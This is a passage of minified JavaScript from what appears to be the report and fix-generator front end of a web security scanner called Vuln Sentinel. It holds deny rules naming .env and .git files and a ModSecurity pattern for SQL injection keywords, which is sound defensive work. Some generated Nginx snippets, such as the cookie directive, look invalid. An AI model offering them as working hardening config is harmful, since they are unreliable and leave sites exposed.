class="ring" style="background:'+Yt(e.score)+'">',n+='<div class="val" style="color:#fff">'+e.score+"</div>",n+='<div class="lbl" style="color:rgba(255,255,255,0.7)">复测前</div>',n+="</div>",n+='<div class="tag">复测前</div>',n+="</div>",n+='<div class="score-ring-item">',n+='<div class="ring" id="score-after-ring" style="background:'+Yt(I)+'">',n+='<div class="val" style="color:#fff">'+I+"</div>",n+='<div class="lbl" style="color:rgba(255,255,255,0.7)">复测后</div>',n+="</div>",n+='<div class="tag">复测后</div>',n+="</div>",n+="</div>",n+='<div class="score-improve" id="score-diff"> 提升 <strong>'+(I-e.score)+"</strong> 分 <span>（"+e.score+" -> "+I+"）</span></div>",n+='<div class="score-rules"><p>评分规则：基础 100 分 - 高风险(18) - 中风险(10) - 低风险(4) + 修复配置(+12) + PR修复(+10)</p></div>',n+="</div>",e.ssl_info&&e.ssl_info.has_cert){n+='<div class="card fade-in-up" style="animation-delay:0.32s">',n+='<div class="card-title"> SSL 证书信息</div>';let d=e.ssl_info;n+='<div style="display:grid;grid-template-columns:1fr 1fr;gap:8px;font-size:13px">',n+='<div><span style="color:var(--text-lighter)">域名:</span> '+k(d.subject||"N/A")+"</div>",n+='<div><span style="color:var(--text-lighter)">签发机构:</span> '+k(d.issuer||"N/A")+"</div>",n+='<div><span style="color:var(--text-lighter)">TLS 版本:</span> '+k(d.version||"N/A")+"</div>",n+='<div><span style="color:var(--text-lighter)">密码套件:</span> '+k(d.cipher||"N/A")+"</div>",n+='<div><span style="color:var(--text-lighter)">剩余天数:</span> '+(d.days_left!=null?d.days_left+" 天":"N/A")+"</div>",n+='<div><span style="color:var(--text-lighter)">过期时间:</span> '+k(d.not_after||"N/A")+"</div>",d.san&&d.san.length>0&&(n+='<div style="grid-column:1/-1"><span style="color:var(--text-lighter)">SAN:</span> '+k(d.san.join(", "))+"</div>"),n+="</div>",d.expired?n+='<div style="margin-top:8px;padding:6px 10px;background:rgba(199,84,80,0.1);border-radius:2px;color:var(--danger);font-size:12px;font-weight:600">证书已过期！</div>':d.days_left!=null&&d.days_left<30&&(n+='<div style="margin-top:8px;padding:6px 10px;background:rgba(240,167,50,0.1);border-radius:2px;color:var(--warning);font-size:12px;font-weight:600">证书将在 '+d.days_left+" 天后过期</div>"),d.weak&&(n+='<div style="margin-top:8px;padding:6px 10px;background:rgba(240,167,50,0.1);border-radius:2px;color:var(--warning);font-size:12px;font-weight:600">使用弱加密协议/套件</div>'),n+="</div>"}if(e.waf&&e.waf.length>0&&(n+='<div class="card fade-in-up" style="animation-delay:0.34s">',n+='<div class="card-title"> WAF 防护检测</div>',n+='<div style="display:flex;flex-wrap:wrap;gap:8px;margin-bottom:10px">',e.waf.forEach(function(d){n+='<span style="display:inline-flex;align-items:center;gap:4px;padding:4px 10px;background:rgba(59,130,246,0.15);color:#4b6eaf;border:1px solid rgba(59,130,246,0.3);border-radius:2px;font-size:12px;font-weight:600">'+k(d.name)+"</span>"}),n+="</div>",n+='<div style="padding:8px 12px;background:rgba(59,130,246,0.06);border-radius:2px;font-size:12px;color:var(--text-light);line-height:1.5">',n+="WAF 提供应用层防护，但不能替代 HSTS、CSP、Cookie 安全策略等配置。下方发现的缺失项仍需修复。",n+="</div>",n+="</div>"),e.sensitive_paths&&e.sensitive_paths.length>0){let d=e.sensitive_paths.filter(function($){return $.exposed}),A=e.sensitive_paths.filter(function($){return $.suspect}),J=e.sensitive_paths.filter(function($){return $.info}),j=e.sensitive_paths.filter(function($){return!$.exposed&&!$.suspect&&!$.info});n+='<div class="card fade-in-up" style="animation-delay:0.36s">',n+='<div class="card-title"> 敏感路径探测</div>',d.length>0&&(n+='<div style="margin-bottom:12px">',n+='<div style="font-size:13px;font-weight:700;color:var(--danger);margin-bottom:6px;padding:4px 8px;background:rgba(199,84,80,0.08);border-radius:2px;border-left:3px solid var(--danger)"> 确认漏洞 ('+d.length+")</div>",n+='<div style="font-size:12px;line-height:2">',d.forEach(function($){n+='<div style="color:var(--danger)">'+k($.path)+' <span style="color:var(--text-lighter)">['+$.status+"]</span>  已暴露 ("+($.size||"-")+" bytes)</div>"}),n+="</div></div>"),A.length>0&&(n+='<div style="margin-bottom:12px">',n+='<div style="font-size:13px;font-weight:700;color:var(--warning);margin-bottom:6px;padding:4px 8px;background:rgba(240,167,50,0.08);border-radius:2px;border-left:3px solid var(--warning)">疑似风险 ('+A.length+")</div>",n+='<div style="font-size:12px;line-height:2">',A.forEach(function($){n+='<div style="color:var(--warning)">'+k($.path)+' <span style="color:var(--text-lighter)">['+$.status+"]</span> "+k($.reason||"疑似误报，需复核")+"</div>"}),n+="</div></div>"),J.length>0&&(n+='<div style="margin-bottom:12px">',n+='<div style="font-size:13px;font-weight:700;color:#4b6eaf;margin-bottom:6px;padding:4px 8px;background:rgba(59,130,246,0.08);border-radius:2px;border-left:3px solid #4b6eaf">信息： 公开信息 ('+J.length+")</div>",n+='<div style="font-size:12px;line-height:2">',J.forEach(function($){n+='<div style="color:#4b6eaf">'+k($.path)+' <span style="color:var(--text-lighter)">['+$.status+"]</span> 信息： 公开信息</div>"}),n+="</div></div>"),j.length>0&&(n+='<div style="font-size:12px;line-height:2">',j.forEach(function($){$.protected?n+='<div style="color:var(--success)">'+k($.path)+' <span style="color:var(--text-lighter)">['+$.status+"]</span>  已保护</div>":n+='<div style="color:var(--text-lighter)">'+k($.path)+' <span style="color:var(--text-lighter)">['+$.status+"]</span></div>"}),n+="</div>"),n+="</div>"}if(e.crawled_pages&&e.crawled_pages.length>0&&(n+='<div class="card fade-in-up" style="animation-delay:0.38s">',n+='<div class="card-title"> 爬取页面 ('+e.crawled_pages.length+" 页)</div>",n+='<div style="font-size:12px;line-height:2;max-height:200px;overflow-y:auto">',e.crawled_pages.forEach(function(d){n+='<div style="display:flex;align-items:center;gap:6px;padding:4px 0;border-bottom:1px solid var(--border-light)">',n+='<span style="color:'+(d.status===200?"var(--success)":"var(--warning)")+';font-weight:600;min-width:30px">['+d.status+"]</span>",n+='<span style="flex:1;overflow:hidden;text-overflow:ellipsis;white-space:nowrap" title="'+k(d.url)+'">'+k(d.url)+"</span>",d.forms>0&&(n+='<span style="color:var(--warning);font-size:12px">'+d.forms+" 表单</span>"),d.inputs>0&&(n+='<span style="color:var(--primary);font-size:12px">'+d.inputs+" 输入框</span>"),n+="</div>"}),n+="</div></div>"),e.vuln_tests&&e.vuln_tests.length>0){let d=e.vuln_tests.filter(function(J){return J.vulnerable}).length,A=e.vuln_tests.length;n+='<div class="card fade-in-up" style="animation-delay:0.40s">',n+='<div class="card-title"> 参数与表单验证</div>',n+='<div style="display:flex;gap:12px;margin-bottom:10px;font-size:13px">',n+='<span style="color:var(--text-secondary)">检测项总数: <strong>'+A+"</strong></span>",n+='<span style="color:'+(d>0?"var(--danger)":"var(--success)")+'">发现漏洞: <strong>'+d+"</strong></span>",n+="</div>",n+='<div style="font-size:12px;line-height:1.8;max-height:180px;overflow-y:auto">',e.vuln_tests.forEach(function(J){let j=J.vulnerable?"var(--danger)":"var(--text-lighter)",$=(J.vulnerable,"");n+='<div style="color:'+j+';padding:2px 0">',n+=$+" ["+J.type+"] "+k(J.param)+"="+k(J.payload)+" ("+k(J.url.substring(0,50))+"...)</div>"}),n+="</div></div>"}e.scan_type==="deep"&&(n+='<div style="text-align:center;margin:12px 0">',n+='<span style="display:inline-block;padding:4px 14px;background:rgba(75,110,175,0.1);color:var(--primary);border-radius:2px;font-size:12px;font-weight:600">深度扫描模式 - 含参数与表单验证</span>',n+="</div>");let C=e.findings.filter(function(d){return d.owasp==="A05 安全配置错误"||d.owasp==="A02 加密机制失效"||d.name.indexOf("缺少")===0});C.length>0&&(n+='<div class="card fade-in-up" style="animation-delay:0.42s">',n+='<div class="card-title"> 一键生成修复配置</div>',n+='<p style="font-size:13px;color:var(--text-secondary);margin-bottom:10px">检测到 '+C.length+" 个配置类问题，可自动生成 Nginx 修复配置。</p>",n+='<div class="fixer-btns">',n+='<button class="fixer-btn primary" onclick="goToFixerWithScanResult()"> 生成修复配置</button>',n+='<div class="report-download-dropdown">',n+='<button class="pdf-download-btn" onclick="toggleReportDropdown()"> 下载报告 <span style="font-size:11px">▼</span></button>',n+='<div class="report-dropdown-menu" id="report-dropdown">',n+=`<div onclick="downloadReport('pdf');toggleReportDropdown()" style="padding:8px 14px;cursor:pointer;font-size:13px;display:flex;align-items:center;gap:8px" onmouseover="this.style.background='var(--bg-secondary)'" onmouseout="this.style.background='transparent'">`,n+='<span>PDF</span><span>PDF 格式</span><span style="margin-left:auto;font-size:12px;color:var(--text-secondary)">适合打印存档</span>',n+="</div>",n+=`<div onclick="downloadReport('html');toggleReportDropdown()" style="padding:8px 14px;cursor:pointer;font-size:13px;display:flex;align-items:center;gap:8px" onmouseover="this.style.background='var(--bg-secondary)'" onmouseout="this.style.background='transparent'">`,n+='<span>HTML</span><span>HTML 格式</span><span style="margin-left:auto;font-size:12px;color:var(--text-secondary)">精美可交互</span>',n+="</div>",n+="</div></div>",n+='<button class="fixer-btn success" id="verify-fix-btn" onclick="verifyFix()"> 验证修复效果</button>',n+="</div>",n+="</div>"),n+='<div class="card fade-in-up" style="animation-delay:0.7s;background:#3c3f41,rgba(115,201,144,0.02));border:1px solid rgba(115,201,144,0.2);text-align:center">',n+='<h3 class="card-title" style="color:var(--success)"> 扫描完成</h3>',n+='<p style="color:var(--text-secondary);margin-bottom:16px">将修复配置应用到服务器后，点击下方按钮重新扫描验证效果</p>',n+='<div style="display:flex;gap:10px;justify-content:center;flex-wrap:wrap">',n+='<button class="btn btn-primary" onclick="verifyFix()"> 验证修复效果</button>',n+='<button class="btn btn-secondary" onclick="shareResult()"> 分享报告</button>',n+=`<button class="btn btn-secondary" onclick="downloadReport('pdf')"> 下载 PDF</button>`,n+="</div>",n+="</div>",n+='<div class="card fade-in-up" style="animation-delay:0.72s;background:#3c3f41,rgba(168,85,247,0.04));border:1px solid rgba(75,110,175,0.2)">',n+='<div class="card-title"> PDF 报告内容说明</div>',n+='<div style="font-size:12px;color:var(--text-secondary);line-height:1.8">',n+="<div> <strong>风险摘要</strong>：确认漏洞数 / 疑似风险数 / 配置缺失数总览</div>",n+="<div> <strong>证据详情</strong>：每个 finding 的响应头值、敏感路径内容片段、WAF 检测依据</div>",n+="<div> <strong>建议</strong>：按服务器类型（Nginx、Apache、Express、Flask、Spring Boot、Cloudflare）分类的修复配置，含优先级排序</div>",n+="<div> <strong>复测结果</strong>：上次 vs 本次分数对比、新增问题、已修复问题列表</div>",n+="<div> <strong>评分变化</strong>：如有历史记录，展示分数变化趋势</div>",n+="</div>",n+='<div style="margin-top:10px;text-align:center">',n+=`<button class="btn btn-primary" onclick="downloadReport('pdf')"> 下载 PDF 报告</button>`,n+="</div>",n+="</div>";let P=e.sensitive_paths?e.sensitive_paths.filter(function(d){return d.exposed}).length:0,M=e.sensitive_paths?e.sensitive_paths.filter(function(d){return d.suspect}).length:0,D=e.sensitive_paths?e.sensitive_paths.filter(function(d){return d.info}).length:0,F=e.findings?e.findings.filter(function(d){return d.name.indexOf("缺少")===0}).length:0,W=e.findings?e.findings.filter(function(d){return d.type==="config"&&d.name.indexOf("缺少")!==0}).length:0,ee=[];if(P>0?ee.push("发现 "+P+" 个确认级敏感文件泄露"):ee.push("未发现确认级敏感文件泄露"),M>0&&ee.push("检测到 "+M+" 个疑似 WAF/登录页响应"),F>0||W>0){let d=F+W;ee.push("另有 "+d+" 项安全响应头/配置缺失")}let E=ee.join("，")+"。";n+='<div class="card fade-in-up" style="animation-delay:0.72s;background:#3c3f41,rgba(168,85,247,0.04));border:1px solid rgba(75,110,175,0.2)">',n+='<div class="card-title"> 扫描总评</div>',n+='<div style="font-size:14px;line-height:1.8;font-weight:500">'+k(E)+"</div>",n+='<div style="margin-top:10px;font-size:12px;line-height:2">',P>0&&(n+='<div style="color:var(--danger)"> 确认漏洞：'+P+" 个敏感文件可直接访问，需立即修复</div>"),M>0&&(n+='<div style="color:var(--warning)">疑似风险：'+M+" 个路径返回 200，但内容命中 WAF/登录页/反爬特征，因此不判定为真实泄露，建议复核</div>"),D>0&&(n+='<div style="color:var(--primary)">信息： 公开信息：'+D+" 个路径为公开协议文件（如 robots.txt），仅作为信息项展示</div>"),F>0&&(n+='<div style="color:var(--text-secondary)">&#x2022; 配置缺失：'+F+" 个安全响应头未配置</div>"),n+="</div>",e.restricted?(n+='<div style="margin-top:10px;padding:8px 12px;background:rgba(240,167,50,0.1);border-radius:2px;color:var(--warning);font-size:12px;line-height:1.6">',n+="<strong>受限扫描提示</strong><br/>",n+="目标存在 WAF / CDN / 登录 / 反爬限制，可能影响结果完整性。建议优先扫主域名，必要时先完成验证。",n+="</div>"):P===0&&M===0&&(F>0||W>0)&&(n+='<div style="margin-top:10px;padding:8px 12px;background:rgba(115,201,144,0.08);border-radius:2px;color:var(--success);font-size:12px">',n+=" 未发现敏感文件泄露，整体风险可控。建议优先补充缺失的安全响应头以提升评分。",n+="</div>"),n+="</div>",(function(){let d="",A="",J=!1,j="",$="",U=!1,ie="",B="",L=!1,te=e.findings.some(function(ne){return ne.type==="exposed"||ne.name&&ne.name.indexOf("敏感路径")>=0}),K=e.findings.some(function(ne){return ne.severity==="high"&&ne.name&&(ne.name.indexOf("HSTS")>=0||ne.name.indexOf("CSP")>=0)}),V=e.findings.some(function(ne){return(ne.severity==="medium"||ne.severity==="low")&&ne.type==="config"}),ge=e.findings.some(function(ne){return ne.name&&ne.name.indexOf("Server")>=0}),re=e.findings.filter(function(ne){return ne.severity==="high"&&ne.name&&ne.name.indexOf("缺少")===0}),oe=e.findings.filter(function(ne){return(ne.severity==="medium"||ne.severity==="low")&&ne.name&&ne.name.indexOf("缺少")===0});if(te?(d="修复 exposed 敏感路径（限制 .env/.git 等文件访问）",A="预计提升 20 分",J=!1):K?(d="修复 high severity 响应头缺失（CSP / HSTS）",A="预计提升 15 分",J=!1):(d="无紧急暴露路径，响应头配置良好",A="保持当前状态",J=!0),V||ge||oe.length>0){let ne=[];oe.length>0&&ne.push("补充 "+oe.length+" 个 medium/low 响应头"),ge&&ne.push("隐藏 Server 版本信息"),j=ne.join(" + ")||"检查并优化配置项",$="预计提升 8 分",U=!1}else j="medium/low 配置已完善，Server 信息已隐藏",$="无需操作",U=!0;ie="生成修复配置后重新扫描，确认分数提升",B="验证闭环",L=J&&U;let ae=function(ne){return ne?'<span style="display:inline-flex;align-items:center;gap:4px;background:rgba(115,201,144,0.15);color:#73c990;border:1px solid rgba(115,201,144,0.3);border-radius:2px;padding:2px 10px;font-size:12px;font-weight:600"> 已完成</span>':'<span style="display:inline-flex;align-items:center;gap:4px;background:rgba(240,167,50,0.15);color:#f0a732;border:1px solid rgba(240,167,50,0.3);border-radius:2px;padding:2px 10px;font-size:12px;font-weight:600"> 未开始</span>'};n+='<div class="card fade-in-up" style="animation-delay:0.75s;background:#3c3f41,rgba(16,185,129,0.04));border:1px solid rgba(115,201,144,0.2)">',n+='<div class="card-title"> 修复优先级路线</div>',n+='<div style="display:flex;flex-direction:column;gap:10px">',n+='<div style="background:rgba(0,0,0,0.15);border:1px solid rgba(115,201,144,0.15);border-radius:2px;padding:12px 14px">',n+='<div style="display:flex;align-items:center;justify-content:space-between;margin-bottom:6px">',n+='<strong style="font-size:13px;color:#73c990">1. 第一步（立即）</strong>',n+=ae(J),n+="</div>",n+='<div style="font-size:12px;color:var(--text-secondary);line-height:1.6">'+d+"</div>",n+='<div style="margin-top:6px;font-size:12px;color:#73c990;font-weight:600">'+A+"</div>",n+="</div>",n+='<div style="text-align:center;color:rgba(115,201,144,0.6);font-size:16px">-></div>',n+='<div style="background:rgba(0,0,0,0.15);border:1px solid rgba(115,201,144,0.15);border-radius:2px;padding:12px 14px">',n+='<div style="display:flex;align-items:center;justify-content:space-between;margin-bottom:6px">',n+='<strong style="font-size:13px;color:#73c990">2. 第二步（今天）</strong>',n+=ae(U),n+="</div>",n+='<div style="font-size:12px;color:var(--text-secondary);line-height:1.6">'+j+"</div>",n+='<div style="margin-top:6px;font-size:12px;color:#73c990;font-weight:600">'+$+"</div>",n+="</div>",n+='<div style="text-align:center;color:rgba(115,201,144,0.6);font-size:16px">-></div>',n+='<div style="background:rgba(0,0,0,0.15);border:1px solid rgba(115,201,144,0.15);border-radius:2px;padding:12px 14px">',n+='<div style="display:flex;align-items:center;justify-content:space-between;margin-bottom:6px">',n+='<strong style="font-size:13px;color:#73c990">3. 第三步（复测）</strong>',n+=ae(L),n+="</div>",n+='<div style="font-size:12px;color:var(--text-secondary);line-height:1.6">'+ie+"</div>",n+='<div style="margin-top:6px;font-size:12px;color:#73c990;font-weight:600">'+B+"</div>",n+="</div>",n+="</div></div>"})(),n+='<div style="margin-top:20px;padding:16px;background:var(--bg-secondary);border-radius:2px;font-size:12px;color:var(--text-secondary)">',n+='<div style="font-weight:600;margin-bottom:8px">交付说明</div>',n+="<div>本次交付覆盖：HTTPS/TLS 配置、安全响应头（HSTS/CSP/X-Frame-Options 等 15+ 项）、Cookie 安全属性、CORS 策略、敏感路径暴露、登录态与重定向风险、弱口令与限流策略、XSS / SQL 注入 / SSRF 线索识别、WAF 识别。</div>",n+='<div style="margin-top:4px">不进行：破坏性攻击、主动利用、授权外目标测试和深度渗透动作。</div>',n+='<div style="margin-top:4px;color:var(--text-light)">如需更全面的安全评估，可在当前报告基础上追加专项复测或人工审计。</div>',n+='<div style="margin-top:8px;font-weight:600">如何验收</div>',n+="<div>每个发现项都附有请求、响应、命中签名和摘要信息。建议先看证据，再结合二次扫描结果和原始响应确认；复测后重新扫描，对比评分和证据变化即可验证效果。</div>",n+='<div style="margin-top:8px;font-weight:600">证据分层</div>',n+="<div>“已验证”表示证据充分；“建议复核”表示线索较强但仍建议人工确认；“待人工复核”表示命中线索较弱，需人工再看一眼。</div>",n+='<div style="margin-top:8px;font-weight:600">适用范围</div>',n+="<div>本报告覆盖 HTTP/TLS 配置、安全响应头、Cookie 标记、CORS、敏感路径、登录态/重定向线索、基础注入线索和 WAF 识别，不包含破坏性利用或深度渗透动作。</div>",n+='<div style="margin-top:8px;font-weight:600">交付声明</div>',n+="<div>本报告由 Vuln Sentinel 自动生成，仅反映扫描时刻的目标配置状况，可用于客户交付、项目验收和修复跟踪，不构成完整安全审计结论。</div>",n+="</div>";let H=document.getElementById("result-content");if(!H){setTimeout(function(){jt(e)},0);return}H.innerHTML=n,lr(e),dr(e.score)}catch(t){console.error("renderResult error:",t);let i=document.getElementById("result-content");i&&(i.innerHTML='<div class="card" style="text-align:center;padding:40px 20px"><div style="font-size:48px;margin-bottom:12px">!</div><h3 style="color:var(--danger);margin-bottom:8px">报告渲染出错</h3><p style="color:var(--text-secondary);font-size:13px;margin-bottom:16px">页面在渲染扫描报告时遇到问题，但扫描数据本身是完整的。</p><p style="color:var(--text-lighter);font-size:12px;margin-bottom:16px">错误信息：'+k(t.message||String(t))+'</p><button class="btn btn-primary" onclick="location.reload()"> 刷新页面重试</button></div>')}}function wo(){if(!ce||!ce.redirect_reason){z("无法识别跳转目标地址");return}let t=ce.redirect_reason.match(/https?:\/\/[^\s\)]+/);if(t&&t[0]){let i=t[0],s=document.getElementById("scan-url");s&&(s.value=i),Ji()}else z("无法识别跳转目标地址")}function ko(){if(!ce||!ce.scan_id){z("当前结果暂不支持分享");return}_t(1).then(function(e){let t=((e.data||e).history||[])[0];if(!t||!t.share_id){z("分享链接生成失败");return}let i=window.location.origin+"/api/share/"+t.share_id;navigator.clipboard&&navigator.clipboard.writeText?navigator.clipboard.writeText(i).then(function(){z("分享链接已复制到剪贴板")}):prompt("复制以下分享链接：",i)})}function _o(){let e='<div class="card fade-in-up" style="background:#3c3f41,rgba(168,85,247,0.04));border:1px solid rgba(75,110,175,0.2);text-align:center">';e+='<div style="font-size:18px;margin-bottom:8px"></div>',e+='<div style="font-size:15px;font-weight:700;margin-bottom:6px">客户交付报告已生成</div>',e+='<div style="font-size:12px;color:var(--text-secondary);line-height:1.7;margin-bottom:12px">',e+="报告包含以下内容：<br>",e+=" 风险摘要（已验证、建议复核、待人工复核）<br>",e+=" 证据清单（响应头值、敏感路径片段、置信度、WAF 检测依据）<br>",e+=" 修复建议（按业务优先级分类，含处置顺序）<br>",e+=" 复测结果（上次与本次分数对比、新增与已修复问题）<br>",e+=" 评分变化趋势（如有历史记录）",e+="</div>",e+=`<button class="btn btn-primary" onclick="downloadReport('pdf')"> 立即下载 PDF</button>`,e+="</div>";let t=document.getElementById("result-content");t&&t.insertAdjacentHTML("afterbegin",e)}function So(e){kr(e)}function kr(e){document.querySelectorAll(".result-list-item").forEach(function(s){s.classList.remove("active")});let t=document.getElementById("finding-list-"+e);t&&t.classList.add("active"),document.querySelectorAll(".finding-detail").forEach(function(s){s.classList.remove("active")});let i=document.getElementById("finding-detail-"+e);i&&i.classList.add("active")}function Eo(){ue("gen-fix-btn",!0);try{if(!ce){ue("gen-fix-btn",!1);return}let e=document.getElementById("gen-fix-input"),t=document.getElementById("gen-fix-output");if(!e||!t){ue("gen-fix-btn",!1);return}let i=e.value.trim();if(!i){t.innerHTML='<div style="color:var(--warning);font-size:13px;margin-top:8px">请输入服务器配置内容</div>',ue("gen-fix-btn",!1);return}let s=zo(ce.findings,i);t.innerHTML='<div style="margin-top:14px"><div class="finding-section"><h4>复测后配置</h4><div class="code-block">'+k(s.fixed)+`</div></div><div class="fixer-btns" style="margin-top:10px"><button class="fixer-btn success" onclick="copyText(this, '`+btoa(encodeURIComponent(s.fixed))+`')"> 复制配置</button></div></div>`}catch(e){console.error("generateFixFromResult error:",e);let t=document.getElementById("gen-fix-output");t&&(t.innerHTML='<div style="color:var(--danger);font-size:13px;margin-top:8px">错误： 生成失败：'+k(e.message||String(e))+"</div>")}finally{ue("gen-fix-btn",!1)}}function zo(e,t){try{Array.isArray(e)||(e=[]),typeof t!="string"&&(t="");let i=t,s=/server\s*\{/.test(i);s||(i=`server {
    listen 80;
    server_name example.com;
    root /var/www/html;
    index index.html;

`);let r=[],a=[];if(e.forEach(function(o){let n=o.name||"",l=o.type||"config",u=String(l||"").toLowerCase(),g=o.fix||"";n.indexOf("缺少 ")===0&&(n.indexOf("HSTS")>=0||n.indexOf("CSP")>=0||n.indexOf("X-Frame")>=0||n.indexOf("X-Content")>=0||n.indexOf("Referrer")>=0||n.indexOf("Permissions")>=0)?g&&r.push(g):n.indexOf("敏感路径")>=0||n.indexOf("敏感文件")>=0?a.push(`location ~ /(.env|.git|.*.sql|.*.zip|.*.bak) {
    deny all;
    return 403;
}`):n.indexOf("信息泄露")>=0||n.indexOf("Server")>=0?r.push("server_tokens off;"):n.indexOf("Cookie")>=0?r.push("proxy_cookie_path / /; HttpOnly; Secure; SameSite=Strict;"):n.indexOf("CORS")>=0?r.push("add_header Access-Control-Allow-Origin 'https://your-domain.com' always;"):(u==="xss"||n.toLowerCase().indexOf("xss")>=0)&&g?r.push(`add_header Content-Security-Policy "default-src 'self'; script-src 'self'" always;`):(u==="csrf"||n.toLowerCase().indexOf("csrf")>=0||n.toLowerCase().indexOf("xsrf")>=0)&&g?a.push("# CSRF: enforce token validation, SameSite cookies, and Origin/Referer checks."):(u==="traversal"||n.toLowerCase().indexOf("path traversal")>=0||n.indexOf("目录穿越")>=0)&&g?a.push("# Traversal: normalize paths and restrict access to an allowed base directory."):(u==="ssrf"||n.toLowerCase().indexOf("ssrf")>=0)&&g?a.push("# SSRF: validate targets, block private IP ranges, and resolve DNS before fetching."):(u==="auth_weakness"||n.indexOf("认证")>=0||n.indexOf("登录")>=0)&&g?a.push("# Authentication: add CSRF tokens, secure cookies, X-Frame-Options, and centralized auth middleware."):(u==="bruteforce_protection"||n.indexOf("防爆破")>=0||n.indexOf("限流")>=0)&&g?a.push("# Brute force protection: add login throttling, account lockout, CAPTCHA/2FA, and audit logging."):(u==="unauthorized_access"||n.indexOf("未授权")>=0||n.indexOf("越权")>=0)&&g?a.push("# Unauthorized access: protect sensitive routes with authentication and object-level authorization."):(u==="api_auth_missing"||n.indexOf("API 鉴权")>=0)&&g?a.push("# API authorization: require authentication and object-level authorization for every sensitive endpoint."):(u==="sensitive_config_exposure"||n.indexOf("敏感配置")>=0)&&g?a.push("# Sensitive config: deny access to .env/.git/backups and remove secrets from public artifacts."):(u==="clickjacking"||n.indexOf("点击劫持")>=0||n.indexOf("X-Frame-Options")>=0)&&g?a.push("# Clickjacking: set X-Frame-Options or frame-ancestors to block unauthorized embedding."):(u==="file_upload"||n.indexOf("文件上传")>=0||n.indexOf("上传")>=0)&&g?a.push("# File upload: restrict extensions, verify MIME type, scan content, and store uploads outside web root."):(u==="logic_bypass"||n.indexOf("逻辑绕过")>=0||n.indexOf("业务绕过")>=0)&&g?a.push("# Logic bypass: enforce server-side state checks, step order, and authorization at every transition."):(u==="cmdi"||n.toLowerCase().indexOf("command injection")>=0||n.indexOf("命令注入")>=0)&&g?a.push("# Command injection: avoid shell=True, use argument arrays, and whitelist every executable argument."):(u==="xxe"||n.toLowerCase().indexOf("xxe")>=0||n.indexOf("xml external entity")>=0)&&g?a.push("# XXE: disable DTD and external entities, and use safe XML parser settings."):(u==="idor"||n.toLowerCase().indexOf("idor")>=0||n.indexOf("对象级")>=0)&&g?a.push("# IDOR: enforce object-level authorization on every record lookup."):(u==="deserialization"||n.toLowerCase().indexOf("deserialization")>=0||n.indexOf("反序列化")>=0)&&g?a.push("# Deserialization: forbid untrusted object graphs, add allowlists, and sign payloads before loading."):(u==="ssti"||n.indexOf("模板注入")>=0)&&g?a.push("# Template engine: enable auto-escaping and never concatenate user input into expressions."):(u==="open_redirect"||n.indexOf("开放重定向")>=0)&&g?a.push("# Redirects: validate targets against a whitelist and allow only trusted relative paths."):u==="sqli"&&g&&a.push('# ModSecurity: SecRule ARGS "(OR|UNION)" "deny,status:403"')}),r.length>0||a.length>0)if(s){let o=i.lastIndexOf("}"),n=i.substring(0,o),l=i.substring(o);r.length>0&&(n+=`
    # === 安全响应头（由漏洞哨兵生成） ===
`,r.forEach(function(u){u.split(`
`).forEach(function(c){c.trim()&&(n+="    "+c.trim()+`
`)})})),a.length>0&&(n+=`
    # === 拦截规则（由漏洞哨兵生成） ===
`,a.forEach(function(u){n+="    "+u+`
`})),i=n+l}else r.forEach(function(o){i+=o+`
`}),a.forEach(function(o){i+=o+`
`}),i+=`}
`;return{fixed:i}}catch(i){return console.error("generateFixFromFindings error:",i),{fixed:t||"",error:i.message||String(i)}}}function Co(){if(!ce){z("请先完成扫描");return}ue("goto-fixer-btn",!0),Ae("fixer"),z("正在生成修复方案...");let e=ce.url;fe("/api/fix",{method:"POST",body:JSON.stringify({url:e})}).then(function(t){return t.json()}).then(function(t){if(ue("goto-fixer-btn",!1),t.success)Ye=t.fixes,Oi(t.fixes,t.score);else{let i=document.getElementById("fixer-result");i&&(i.innerHTML='<div class="card"><p style="color:var(--danger)">生成失败: '+k(We(t))+"</p></div>")}}).catch(function(t){ue("goto-fixer-btn",!1);let i=_r(ce.findings);Ye=i,Oi(i,ce.score)})}function _r(e){try{Array.isArray(e)||(e=[]);let t={nginx:[],apache:[],express:[],flask:[],spring_boot:[],cloudflare:[],python:[],nodejs:[]};return e.forEach(function(i){let s=i.fix||"";s&&(t.nginx.push(s),t.apache.push(s.replace("add_header","Header set").replace("always;","")),t.express.push("// "+i.name+": "+s.substring(0,60)),t.flask.push("# "+i.name+": "+s.substring(0,60)),t.spring_boot.push("// "+i.name+": "+s.substring(0,60)),t.cloudflare.push("# "+i.name+": "+s.substring(0,60)),t.python.push("# "+i.name+": "+s.substring(0,60)),t.nodejs.push("// "+i.name+": "+s.substring(0,60)))}),t}catch(t){return console.error("generateLocalFixes error:",t),{nginx:[],apache:[],express:[],flask:[],spring_boot:[],cloudflare:[],python:[],nodejs:[]}}}function Oi(e,t){try{(!e||typeof e!="object")&&(e={nginx:[],python:[],nodejs:[],apache:[]});let i=document.getElementById("fixer-scan-prompt"),s=document.getElementById("fixer-lang-tabs"),r=document.getElementById("fixer-result");if(i&&(i.style.display="none"),s&&(s.style.display="block"),!r)return;let a="",o={nginx:"Nginx",python:"Python (Flask)",nodejs:"Node.js (Express)",apache:"Apache"},n={nginx:"",python:"",nodejs:"",apache:""},l=or,u=e[l]||[];if(a+='<div class="card fade-in-up">',a+='<div class="card-title">'+n[l]+" "+o[l]+" 修复代码</div>",a+='<div style="font-size:12px;color:var(--text-lighter);margin-bottom:10px">共 '+u.length+" 条建议，评分: "+(typeof t=="number"&&!isNaN(t)?t:0)+"</div>",u.length===0)a+='<p style="color:var(--success);font-size:13px"> 未检测到需要修复的配置问题</p>';else{let g=u.map(function(c){return typeof c=="string"?c:c&&typeof c=="object"?c.code||"":String(c)}).join(`

`);a+='<div class="code-block" style="max-height:400px;overflow-y:auto">'+k(g)+"</div>",a+='<div class="fixer-btns" style="margin-top:12px">',a+=`<button class="fixer-btn success" onclick="copyFixCodeByLang('`+l+`')"> 复制代码</button>`,a+=`<button class="fixer-btn primary" onclick="downloadFixCode('`+l+`')"> 下载文件</button>`,a+="</div>"}a+='<div style="margin-top:16px;padding-top:12px;border-top:1px solid var(--border-light)">',a+='<div style="font-size:12px;color:var(--text-lighter);margin-bottom:8px">其他语言修复方案：</div>',["nginx","python","nodejs","apache"].forEach(function(g){if(g===l)return;let c=(e[g]||[]).length;a+='<div style="display:flex;justify-content:space-between;padding:4px 0;font-size:13px">',a+="<span>"+n[g]+" "+o[g]+"</span>",a+='<span style="color:var(--text-lighter)">'+c+" 条修复</span>",a+="</div>"}),a+="</div>",a+="</div>",r.innerHTML=a}catch(i){console.error("renderFixResult error:",i);let s=document.getElementById("fixer-result");s&&(s.innerHTML='<div class="card"><p style="color:var(--danger)">渲染修复结果失败: 